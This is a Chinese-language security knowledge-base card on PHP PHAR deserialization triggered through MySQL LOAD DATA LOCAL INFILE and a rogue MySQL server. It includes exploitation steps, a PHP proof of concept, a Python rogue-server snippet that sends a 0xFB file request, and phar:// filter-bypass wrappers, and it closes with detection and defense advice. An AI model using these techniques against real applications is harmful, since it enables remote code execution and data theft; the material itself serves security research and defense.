---
id: web-php-deserialization-mysql-local-infile-phar-trigger-rogue-server
title: PHAR 反序列化冷门触发面：MySQL 客户端 LOAD DATA LOCAL INFILE 'phar://' 读取本地文件，配合伪造 MySQL 服务端下发文件名实现二次反序列化
type: scenario
domain: web
path: web/php/deserialization
technique: phar-trigger-mysql-local-infile-rogue-server
tags:
- php
- phar
- deserialization
- mysql
- local-infile
- rogue-server
- mysqli
- mysqlnd
- second-order
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1248
  verified_at: '2026-12-14T12:27:18+08:00'
  notes: 已对照原文与25张图核对：mysqli LOAD DATA LOCAL INFILE 'phar://' 客户端读文件触发metadata反序列化（图14 __destruct输出）、伪造MySQL服务端0xFB下发phar://文件名实现二次反序列化（图21-23、25）、php://filter/resource=phar:// 绕waf（图24）均与原文一致；卡片0xFB包格式与原文脚本一致。未验证点：PoC未本机复跑；原文PHP 7.2.1为测试环境，无组件受影响版本；PHP8.0+metadata不再自动反序列化已注明。关联wikilink全部存在。
url: /docs/web/php/deserialization/web-php-deserialization-mysql-local-infile-phar-trigger-rogue-server/
draft: false
kb_aliases:
- LOAD DATA LOCAL INFILE phar
- mysqlnd phar 反序列化
- 伪造 MySQL 服务端 phar
- 0xFB LOCAL INFILE 请求
- mysql 客户端读取 phar
- phar 二次反序列化
---

## 一句话结论

MySQL 的 `LOAD DATA LOCAL INFILE` 语义是“客户端读取本地文件并发送给服务端”，PHP（mysqlnd）客户端会用 PHP 流打开该路径；当文件名是 `phar://...` 时即进入 phar wrapper、解析 manifest metadata 并反序列化，从而在“数据库客户端”处触发 PHAR 反序列化。配合伪造 MySQL 服务端在认证后下发带任意文件名的 LOCAL INFILE 请求（0xFB 包），可强制受害客户端读取攻击者上传的 phar 文件，实现不依赖应用显式文件操作/unserialize 的二次反序列化。

## 原理

- **LOCAL 的语义**：`LOAD DATA LOCAL INFILE '<file>'` 中文件由**客户端**打开并上传给服务端，而不是服务端读取；PHP 的 mysqlnd（PHP 5.4+ 默认驱动）用 PHP 流包装器打开该本地文件，因此 `phar://`、`compress.zlib://phar://` 等 wrapper 都会生效。
- **phar 触发**：phar wrapper 打开文件时解析 stub 后的 manifest，对 metadata 执行反序列化（PHP < 8.0 自动反序列化；8.0+ 不再自动反序列化 metadata）。metadata 中的 gadget 在解析时触发 `__wakeup`/`__destruct`，即代码执行。
- **直接触发**（应用 SQL 可控）：
  ```php
  $m = mysqli_init();
  mysqli_options($m, MYSQLI_OPT_LOCAL_INFILE, true);
  mysqli_real_connect($m, 'localhost', 'root', 'root', 'test', 3306);
  mysqli_query($m, "LOAD DATA LOCAL INFILE 'phar://phar.phar/test.txt' INTO TABLE users ...");
  ```
  客户端读取 `phar://phar.phar/test.txt` 时触发 metadata 反序列化（原文在 PHP 7.2.1 + mysqlnd 实测 `__destruct` 被调用）。
- **伪造服务端强制触发**：MySQL 协议中服务端可在认证后发送 LOCAL INFILE 请求包（首字节 `0xFB`，后跟文件名），客户端随即读取该文件并回传。攻击者运行伪造 MySQL 服务端（如改自 Gifts/Rogue-MySql-Server），把请求文件名设为 `phar://<目标可写路径>/<上传文件>`；应用只要以攻击者为数据库地址完成连接并发起任意查询，客户端就会读取 phar 并触发反序列化——文件名由服务端决定，应用代码完全不需要把用户输入传给文件函数。
- **二次反序列化**：在利用链中，第一段反序列化（如 `__wakeup`）触发向攻击者 MySQL 服务端的连接/查询（反射调用 `mysqli::init/real_connect/query` 或 SSRF），伪造服务端再下发 phar 路径请求，触发第二段反序列化 gadget 执行命令。
- **为什么成立**：安全边界通常假设“phar 反序列化需要应用把可控路径交给文件函数”；但数据库客户端的 LOCAL INFILE 本身就是一条隐式的“文件函数”，且伪造服务端可以让文件名完全由攻击者控制，扩大了 phar 触发面。

## 触发条件

- PHP 使用 mysqlnd 驱动（默认）且客户端允许 LOCAL INFILE：`mysqli_options($m, MYSQLI_OPT_LOCAL_INFILE, true)`、`PDO::MYSQL_ATTR_LOCAL_INFILE` 或 `mysqli.allow_local_infile=On`（按 PHP 版本/配置）。
- 攻击者能控制数据库连接目标（应用把 host/port 交给用户、或经由 SSRF/反射调用连接攻击者服务端），或应用执行的文件名可被控制。
- 能上传/放置含恶意 metadata 的 phar 文件（GIF89a 伪头可绕过图片检查），并知道其在服务器上的路径（相对/绝对）。
- PHP < 8.0 时 metadata 自动反序列化；8.0+ 需应用显式反序列化 phar 内容，本路径通常失效。

## 利用步骤

1. 生成恶意 phar：stub 以 `GIF89a` 开头 + `<?php __HALT_COMPILER(); ?>`，metadata 设为 gadget 对象（如 `__destruct` 中 `system($cmd)`），上传到目标可写目录并确认路径。
2. 直接触发：若 SQL/文件名可控，执行 `LOAD DATA LOCAL INFILE 'phar://<路径>/x' INTO TABLE ...`（客户端需开启 LOCAL INFILE），客户端读取时触发反序列化。
3. 伪造服务端触发：在 VPS 运行伪造 MySQL 服务端（默认 3306/自定义端口），握手与认证回包后发送 `0xFB` + `phar://<路径>/x`；诱导应用连接该服务端并执行任意查询（应用代码中反射调用 mysqli 方法、或连接参数可控）。
4. 客户端回传 phar 文件内容的同时完成 metadata 反序列化，gadget 执行命令（可换成 curl 外带数据、反弹 shell）。
5. 若目标过滤 `phar://` 前缀，可换 `compress.zlib://phar://`、`php://filter/resource=phar://` 等嵌套形式（见关联卡）。

## PoC

```php
<?php
// 直接触发：客户端读 phar:// 即反序列化 metadata
class TestObject {
    public $data = 'hello';
    function __destruct(){ echo $this->data, ' Destruct called'; }
}
$m = mysqli_init();
mysqli_options($m, MYSQLI_OPT_LOCAL_INFILE, true);
mysqli_real_connect($m, 'localhost', 'root', 'root', 'test', 3306);
mysqli_query($m, "LOAD DATA LOCAL INFILE 'phar://phar.phar/test.txt' INTO TABLE users LINES TERMINATED BY '\r\n' IGNORE 1 LINES;");
```

```python
# 伪造 MySQL 服务端核心：认证后主动要求客户端读取 phar
# （基于公开 rogue MySQL 服务端改文件名）
filename = "phar://./upload/xxxx/exp.gif"
conn.sendall(b"\x4a\x00\x00\x00\x0a5.5.53\x00...")   # server greeting
conn.recv(9999)                                       # client auth
conn.sendall(b"\x07\x00\x00\x02\x00\x00\x00\x02\x00\x00\x00")  # auth ok
conn.recv(9999)                                       # client query
wantfile = chr(len(filename)+1) + "\x00\x00\x01\xFB" + filename
conn.sendall(wantfile)                                # 0xFB LOCAL INFILE
content = conn.recv(9999)                             # 客户端回传 phar 内容并已触发反序列化
```

## 变体与关联

- 同属“php_stream_open_wrapper 触发面”的冷门 sink：`PDO::pgsqlCopyFromFile/ToFile`、`ZipArchive::extractTo` 等，见 [[web-php-deserialization-phar-sourcechain-zip-pgsql-sinks]]。
- `phar://` 前缀被过滤时用 `compress.zlib://phar://`、`php://filter/resource=phar://` 绕过，见 [[web-php-deserialization-phar-prefix-wrapper-bypass]]；伪造 MySQL 服务端读任意本地文件（不含 phar 触发）见 [[web-php-deserialization-thinkphp32-imagick-memcache-model-db-delete-pop-chain]] 与 [[pentest-initial-access-adminer-rogue-mysql-file-read-config-webshell]]。
- 变体：`mysqli::query` 换成 `PDO::exec`/`PDO::query`（`PDO::MYSQL_ATTR_LOCAL_INFILE`）；伪造服务端可先下发任意 SQL 结果维持交互，再在需要的时机发 0xFB 请求。
- 边界：libmysqlclient 等不走 PHP 流的客户端、PHP 8.0+（metadata 不再自动反序列化）、客户端关闭 LOCAL INFILE、或无法控制连接目标且 SQL 文件名不可控时，本路径不成立。

## 检测与防御

- 检测：MySQL 客户端侧出现 `LOAD DATA LOCAL INFILE 'phar://...'`/`compress.*://phar://`；出站 MySQL 连接指向非预期地址；服务端异常下发 LOCAL INFILE 请求（0xFB）且文件名为 phar 路径；应用日志中出现 phar 解析/反序列化异常。
- 防御：客户端禁用 LOCAL INFILE（`mysqli.allow_local_infile=Off`、不设置 `MYSQLI_OPT_LOCAL_INFILE`/`PDO::MYSQL_ATTR_LOCAL_INFILE`）；数据库连接地址/凭据不允许用户控制，限制出站 3306；升级 PHP 8.0+ 并移除 gadget 类；`unserialize` 使用 `allowed_classes` 白名单；phar 文件上传后禁止可预测路径被包装器访问。
